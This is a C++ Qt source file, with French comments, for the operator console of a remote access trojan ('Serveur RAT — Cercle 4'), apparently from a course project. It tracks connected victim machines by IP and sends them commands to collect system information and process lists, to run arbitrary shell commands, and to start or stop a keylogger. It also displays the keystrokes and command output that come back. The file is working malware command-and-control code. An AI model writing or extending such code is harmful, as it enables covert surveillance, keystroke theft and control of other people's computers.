#include "MainWindow.hpp"

#include <QVBoxLayout>
#include <QHBoxLayout>
#include <QSplitter>
#include <QGroupBox>
#include <QCloseEvent>
#include <QMessageBox>
#include <QListWidgetItem>
#include <QDateTime>
#include <QStatusBar>

#include <iostream>

// ── Constructeur ─────────────────────────────────────────────────────────────
MainWindow::MainWindow(int port, QWidget* parent)
    : QMainWindow(parent)
    , _clientList(nullptr)
    , _commandSelector(nullptr)
    , _shellInput(nullptr)
    , _sendButton(nullptr)
    , _disconnectButton(nullptr)
    , _responseDisplay(nullptr)
    , _historyDisplay(nullptr)
    , _statusLabel(nullptr)
    , _running(false)
    , _port(port)
    , _nextClientId(1)
    , _selectedClientId(-1)
{
    setWindowTitle("Serveur RAT — Cercle 4");
    setMinimumSize(900, 600);

    setupUi();
    setupConnections();
    startServer();
}

// ── Destructeur ──────────────────────────────────────────────────────────────
MainWindow::~MainWindow()
{
    stopServer();
}

// ── setupUi() ────────────────────────────────────────────────────────────────
void MainWindow::setupUi()
{
    // ── Widget central ───────────────────────────────────────────────────────
    QWidget* central = new QWidget(this);
    setCentralWidget(central);

    // ── Panneau gauche : liste des clients ───────────────────────────────────
    QGroupBox* clientGroup = new QGroupBox("Clients connectés", this);
    QVBoxLayout* clientLayout = new QVBoxLayout(clientGroup);

    _clientList = new QListWidget(this);
    _clientList->setMinimumWidth(220);

    _disconnectButton = new QPushButton("Déconnecter le client", this);
    _disconnectButton->setEnabled(false);

    clientLayout->addWidget(_clientList);
    clientLayout->addWidget(_disconnectButton);

    // ── Panneau droit : commandes + réponses ─────────────────────────────────
    QGroupBox* commandGroup = new QGroupBox("Commandes", this);
    QVBoxLayout* commandLayout = new QVBoxLayout(commandGroup);

    // Sélecteur de commande
    QHBoxLayout* selectorLayout = new QHBoxLayout();
    QLabel* cmdLabel = new QLabel("Commande :", this);
    _commandSelector = new QComboBox(this);
    _commandSelector->addItem("Infos système",    QVariant(static_cast<int>(PacketType::GET_SYSINFO)));
    _commandSelector->addItem("Liste processus",  QVariant(static_cast<int>(PacketType::GET_PROCESSES)));
    _commandSelector->addItem("Exécuter commande",QVariant(static_cast<int>(PacketType::EXEC_CMD)));
    _commandSelector->addItem("Démarrer keylog",  QVariant(static_cast<int>(PacketType::START_KEYLOG)));
    _commandSelector->addItem("Stopper keylog",   QVariant(static_cast<int>(PacketType::STOP_KEYLOG)));

    selectorLayout->addWidget(cmdLabel);
    selectorLayout->addWidget(_commandSelector);

    // Champ pour commande shell
    QHBoxLayout* shellLayout = new QHBoxLayout();
    QLabel* shellLabel = new QLabel("Shell :", this);
    _shellInput = new QLineEdit(this);
    _shellInput->setPlaceholderText("ex: ls -la  (seulement pour EXEC_CMD)");
    _shellInput->setEnabled(false);

    shellLayout->addWidget(shellLabel);
    shellLayout->addWidget(_shellInput);

    // Bouton envoyer
    _sendButton = new QPushButton("Envoyer la commande", this);
    _sendButton->setEnabled(false);

    commandLayout->addLayout(selectorLayout);
    commandLayout->addLayout(shellLayout);
    commandLayout->addWidget(_sendButton);

    // ── Réponse courante ─────────────────────────────────────────────────────
    QGroupBox* responseGroup = new QGroupBox("Réponse", this);
    QVBoxLayout* responseLayout = new QVBoxLayout(responseGroup);

    _responseDisplay = new QTextEdit(this);
    _responseDisplay->setReadOnly(true);
    _responseDisplay->setMinimumHeight(150);

    responseLayout->addWidget(_responseDisplay);

    // ── Historique des commandes ──────────────────────────────────────────────
    QGroupBox* historyGroup = new QGroupBox("Historique", this);
    QVBoxLayout* historyLayout = new QVBoxLayout(historyGroup);

    _historyDisplay = new QTextEdit(this);
    _historyDisplay->setReadOnly(true);
    _historyDisplay->setMinimumHeight(100);

    historyLayout->addWidget(_historyDisplay);

    // ── Panneau droit assemblé ────────────────────────────────────────────────
    QVBoxLayout* rightLayout = new QVBoxLayout();
    rightLayout->addWidget(commandGroup);
    rightLayout->addWidget(responseGroup);
    rightLayout->addWidget(historyGroup);

    // ── Layout principal avec splitter ───────────────────────────────────────
    QHBoxLayout* mainLayout = new QHBoxLayout(central);
    mainLayout->addWidget(clientGroup, 1);

    QWidget* rightPanel = new QWidget(this);
    rightPanel->setLayout(rightLayout);
    mainLayout->addWidget(rightPanel, 3);

    // ── Barre de statut ───────────────────────────────────────────────────────
    _statusLabel = new QLabel("Démarrage du serveur...", this);
    statusBar()->addWidget(_statusLabel);
}

// ── setupConnections() ───────────────────────────────────────────────────────
// Connects tous les signaux aux slots correspondants
void MainWindow::setupConnections()
{
    // Signaux réseau → slots GUI
    // Qt::QueuedConnection garantit que les slots s'exécutent
    // dans le thread principal même si les signaux viennent d'un autre thread
    connect(this, &MainWindow::clientConnected,
            this, &MainWindow::onClientConnected,
            Qt::QueuedConnection);

    connect(this, &MainWindow::clientDisconnected,
            this, &MainWindow::onClientDisconnected,
            Qt::QueuedConnection);

    connect(this, &MainWindow::responseReceived,
            this, &MainWindow::onResponseReceived,
            Qt::QueuedConnection);

    // Signaux UI → slots
    connect(_sendButton, &QPushButton::clicked,
            this, &MainWindow::onSendCommandClicked);

    connect(_disconnectButton, &QPushButton::clicked,
            this, &MainWindow::onDisconnectClientClicked);

    connect(_clientList, &QListWidget::currentRowChanged,
            this, &MainWindow::onClientSelectionChanged);

    // Activer le champ shell seulement pour EXEC_CMD
    connect(_commandSelector, &QComboBox::currentIndexChanged,
            this, [this](int index) {
                PacketType type = static_cast<PacketType>(
                    _commandSelector->itemData(index).toInt());
                _shellInput->setEnabled(type == PacketType::EXEC_CMD);
            });
}

// ── startServer() ────────────────────────────────────────────────────────────
void MainWindow::startServer()
{
    // Callback appelé par LPTF_Socket quand un paquet arrive
    // On capture 'this' pour pouvoir émettre les signaux Qt
    _server.setCallback([this](SOCKET clientSocket,
                                const std::vector<uint8_t>& data) {
        onPacketReceived(clientSocket, data);
    });

    if (!_server.init(_port)) {
        _statusLabel->setText("Erreur : impossible de démarrer sur le port "
                              + QString::number(_port));
        return;
    }

    _running = true;

    // Lancer la boucle réseau dans un thread séparé
    // Le thread principal reste libre pour Qt
    _serverThread = std::thread([this]() {
        _server.run();
    });

    _statusLabel->setText("Serveur actif sur le port "
                          + QString::number(_port));
}

// ── stopServer() ─────────────────────────────────────────────────────────────
void MainWindow::stopServer()
{
    _running = false;
    _server.stop();

    if (_serverThread.joinable())
        _serverThread.join();
}

// ── onPacketReceived() ───────────────────────────────────────────────────────
// Appelé depuis le thread réseau quand un paquet arrive
// On ne touche PAS aux widgets ici — on émet des signaux Qt à la place
void MainWindow::onPacketReceived(SOCKET clientSocket,
                                   const std::vector<uint8_t>& data)
{
    // Vérifier si c'est un nouveau client
    bool isNewClient = true;
    int  clientId    = -1;

    for (auto& pair : _clients) {
        if (pair.second.socket == clientSocket) {
            isNewClient = false;
            clientId    = pair.first;
            break;
        }
    }

    if (isNewClient) {
        // Nouveau client — lui assigner un ID et récupérer son IP
        clientId = _nextClientId++;

        ClientInfo info;
        info.socket = clientSocket;
        info.id     = clientId;

        // Récupérer l'IP depuis la socket
        sockaddr_in addr;
        int addrLen = sizeof(addr);
        getpeername(clientSocket,
                    reinterpret_cast<sockaddr*>(&addr),
                    &addrLen);
        char ipStr[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &addr.sin_addr, ipStr, sizeof(ipStr));
        info.ip = std::string(ipStr);

        _clients[clientId] = info;

        // Émettre le signal — le slot s'exécutera dans le thread Qt
        emit clientConnected(clientId, QString::fromStdString(info.ip));
    }

    // Parser le paquet
    LPTF_Packet packet;
    if (!packet.deserialize(data))
        return;

    // Construire le texte de réponse selon le type
    QString response;
    switch (packet.getType()) {
        case PacketType::PING:
            return;
        case PacketType::RES_SYSINFO:
            response = "[SYSINFO]\n" + QString::fromStdString(packet.getPayloadStr());
            break;
        case PacketType::RES_PROCESSES:
            response = "[PROCESSES]\n" + QString::fromStdString(packet.getPayloadStr());
            break;
        case PacketType::RES_CMD:
            response = "[CMD]\n" + QString::fromStdString(packet.getPayloadStr());
            break;
        case PacketType::RES_KEYLOG:
            response = "[KEYLOG]\n" + QString::fromStdString(packet.getPayloadStr());
            break;
        default:
            response = "[INCONNU]\n" + QString::fromStdString(packet.getPayloadStr());
            break;
    }

    emit responseReceived(clientId, response);
}

// ── onClientConnected() ──────────────────────────────────────────────────────
// S'exécute dans le thread Qt — on peut modifier les widgets ici
void MainWindow::onClientConnected(int clientId, const QString& ip)
{
    QString label = "Client " + QString::number(clientId)
                  + "  —  " + ip;

    QListWidgetItem* item = new QListWidgetItem(label, _clientList);
    item->setData(Qt::UserRole, clientId);

    _statusLabel->setText("Nouveau client connecté : " + ip);
}

// ── onClientDisconnected() ───────────────────────────────────────────────────
void MainWindow::onClientDisconnected(int clientId)
{
    // Trouver et supprimer l'élément de la liste
    for (int i = 0; i < _clientList->count(); i++) {
        QListWidgetItem* item = _clientList->item(i);
        if (item->data(Qt::UserRole).toInt() == clientId) {
            delete _clientList->takeItem(i);
            break;
        }
    }

    _clients.erase(clientId);

    if (_selectedClientId == clientId) {
        _selectedClientId = -1;
        _sendButton->setEnabled(false);
        _disconnectButton->setEnabled(false);
        _responseDisplay->clear();
    }

    _statusLabel->setText("Client " + QString::number(clientId)
                          + " déconnecté");
}

// ── onResponseReceived() ─────────────────────────────────────────────────────
void MainWindow::onResponseReceived(int clientId, const QString& response)
{
    // Afficher dans la zone de réponse principale
    _responseDisplay->setText(response);

    // Ajouter à l'historique avec horodatage et ID client
    QString timestamp = QDateTime::currentDateTime()
                            .toString("[hh:mm:ss]");
    _historyDisplay->append(timestamp
                            + " Client " + QString::number(clientId)
                            + "\n" + response + "\n");
}

// ── onClientSelectionChanged() ───────────────────────────────────────────────
void MainWindow::onClientSelectionChanged()
{
    QListWidgetItem* item = _clientList->currentItem();
    if (!item) {
        _selectedClientId = -1;
        _sendButton->setEnabled(false);
        _disconnectButton->setEnabled(false);
        return;
    }

    _selectedClientId = item->data(Qt::UserRole).toInt();
    _sendButton->setEnabled(true);
    _disconnectButton->setEnabled(true);

    _statusLabel->setText("Client sélectionné : "
                          + QString::number(_selectedClientId));
}

// ── onSendCommandClicked() ───────────────────────────────────────────────────
void MainWindow::onSendCommandClicked()
{
    if (_selectedClientId == -1) {
        _statusLabel->setText("Aucun client sélectionné");
        return;
    }

    SOCKET clientSocket = getSelectedSocket();
    if (clientSocket == INVALID_SOCKET)
        return;

    // Récupérer le type de commande depuis le sélecteur
    PacketType type = static_cast<PacketType>(
        _commandSelector->currentData().toInt());

    LPTF_Packet packet;
    packet.setStatus(PacketStatus::REQUEST);
    packet.setType(type);

    // Pour EXEC_CMD, ajouter le texte de la commande shell
    if (type == PacketType::EXEC_CMD) {
        std::string cmd = _shellInput->text().toStdString();
        if (cmd.empty()) {
            _statusLabel->setText("Entrez une commande shell");
            return;
        }
        packet.setPayload(cmd);
    }

    _server.sendRaw(clientSocket, packet.serialize());
    _statusLabel->setText("Commande envoyée au client "
                          + QString::number(_selectedClientId));
}

// ── onDisconnectClientClicked() ──────────────────────────────────────────────
void MainWindow::onDisconnectClientClicked()
{
    if (_selectedClientId == -1)
        return;

    SOCKET clientSocket = getSelectedSocket();
    if (clientSocket == INVALID_SOCKET)
        return;

    _server.disconnectClient(clientSocket);

    // Le slot onClientDisconnected sera appelé via le signal
    emit clientDisconnected(_selectedClientId);
}

// ── getSelectedSocket() ──────────────────────────────────────────────────────
SOCKET MainWindow::getSelectedSocket() const
{
    auto it = _clients.find(_selectedClientId);
    if (it == _clients.end())
        return INVALID_SOCKET;
    return it->second.socket;
}

// ── closeEvent() ─────────────────────────────────────────────────────────────
void MainWindow::closeEvent(QCloseEvent* event)
{
    stopServer();
    event->accept();
}